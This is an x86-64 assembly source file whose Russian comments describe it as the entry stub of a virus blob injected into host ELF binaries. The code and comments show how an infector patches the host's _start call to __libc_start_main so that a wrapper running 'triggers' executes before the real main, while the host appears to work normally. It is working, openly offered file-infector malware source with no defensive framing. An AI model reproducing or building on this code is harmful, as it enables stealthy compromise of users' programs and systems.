/*
 * entry.S — точка входа вирусного блоба внутри хоста.
 *
 * Инфектор заменяет в _start хоста 6-байтовый
 *     call *__libc_start_main@GOTPCREL(%rip)      (ff 15 <disp32>)
 * на 6-байтовый
 *     call v_entry                                 (e8 <rel32> 90)
 *
 * На момент вызова в rdi лежит адрес настоящей main хоста (так кладёт
 * его crt0). Мы:
 *   1. сохраняем адрес main в v_saved_main (RIP-relative, PIC);
 *   2. подменяем rdi адресом v_wrap — обёртки, которая прогоняет
 *      триггеры и затем вызывает настоящую main;
 *   3. прыгаем в __libc_start_main, чей адрес хранится в слоте
 *      v_blob_config (инфектор записал туда GOT-адрес целевого хоста).
 *
 * Таким образом libc инициализируется штатно, argc/argv/envp доходят
 * до обёртки, а завершение main — обычный ret внутрь libc. Хост без
 * срабатывания триггера работает прозрачно.
 */
    .text
    .globl v_entry
    .type  v_entry, @function
    .extern v_saved_main
    .extern v_wrap
    .extern v_blob_config
v_entry:
    movq %rdi, v_saved_main(%rip)
    leaq v_wrap(%rip), %rdi
    movq v_blob_config(%rip), %rax
    jmp  *%rax
    .size v_entry, .-v_entry
    .section .note.GNU-stack,"",@progbits
